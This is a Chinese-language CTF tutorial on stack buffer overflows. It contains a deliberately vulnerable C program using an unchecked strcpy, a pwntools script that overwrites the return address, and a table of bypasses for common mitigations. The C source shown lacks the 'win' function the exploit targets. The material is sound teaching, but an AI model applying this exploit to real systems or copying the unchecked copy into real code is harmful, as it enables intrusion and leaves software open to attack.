---
title: "Stack Buffer Overflow 入門：從原理到 RIP 控制"
date: "2025-03-15"
tags: ["pwn", "binary-exploitation", "ctf"]
description: "深入探討 Stack Buffer Overflow 的底層原理，從記憶體佈局到 RIP 控制，並附上完整的 pwntools exploit 腳本。"
---

# Stack Buffer Overflow 入門：從原理到 RIP 控制

在二進位漏洞挖掘的世界中，Stack Buffer Overflow 是最基礎也是最重要的攻擊技術之一。本文將從記憶體佈局的角度出發，深入理解這個漏洞的成因，並實際演示如何控制 RIP 寄存器。

## 前置知識

在開始之前，你需要了解以下概念：

- x86-64 呼叫慣例（Calling Convention）
- Stack 的結構與成長方向
- 基本的 GDB 除錯技巧
- Python 3 + pwntools 環境

## 記憶體佈局

當一個函數被呼叫時，Stack 的佈局如下：

```
高位址
┌─────────────────┐
│   caller 參數   │
├─────────────────┤
│   Return Addr   │  ← 我們的目標
├─────────────────┤
│   Saved RBP     │
├─────────────────┤
│   Local Vars    │  ← Buffer 在這裡
└─────────────────┘
低位址
```

## 漏洞成因分析

考慮以下 C 程式碼：

```c
#include <stdio.h>
#include <string.h>

void vulnerable_function(char *input) {
    char buffer[64];
    strcpy(buffer, input);  // 危險！沒有長度檢查
    printf("Input: %s\n", buffer);
}

int main(int argc, char *argv[]) {
    if (argc > 1) {
        vulnerable_function(argv[1]);
    }
    return 0;
}
```

`strcpy()` 不會檢查目標緩衝區的大小，當 `input` 超過 64 bytes 時，就會覆蓋到 Stack 上的其他資料，包括 Saved RBP 和 Return Address。

## 計算 Offset

使用 pwntools 的 cyclic pattern 來找出正確的 offset：

```python
from pwn import *

# 生成 cyclic pattern
pattern = cyclic(200)
print(pattern)

# 在 GDB 中執行後，找到崩潰時的 RIP 值
# 假設 RIP = 0x6161616c61616161
offset = cyclic_find(0x6161616c61616161)
print(f"Offset: {offset}")  # 輸出: 72
```

## 撰寫 Exploit

```python
#!/usr/bin/env python3
from pwn import *

# 設定目標
elf = ELF('./vulnerable')
context.binary = elf

# 目標函數地址（假設 ASLR 關閉）
win_function = elf.symbols['win']

# 構造 payload
offset = 72
payload = b'A' * offset
payload += p64(win_function)

# 執行
p = process('./vulnerable')
p.sendline(payload)
p.interactive()
```

## 防禦機制

現代系統有多種防禦機制：

| 防禦機制 | 說明 | 繞過方式 |
|---------|------|---------|
| Stack Canary | 在 buffer 後放置隨機值 | 洩漏 canary 值 |
| ASLR | 隨機化記憶體位址 | 資訊洩漏 + ROP |
| NX/DEP | 禁止 Stack 執行 | ROP Chain |
| PIE | 隨機化程式基址 | 洩漏 ELF 基址 |

## 結語

Stack Buffer Overflow 是理解更複雜漏洞的基礎。掌握這個技術後，你可以進一步學習 ROP Chain、Heap Exploitation 等進階技術。

下一篇文章將介紹如何在有 Stack Canary 的情況下進行攻擊。

---

*本文所有技術僅用於教育目的與合法的 CTF 競賽。*
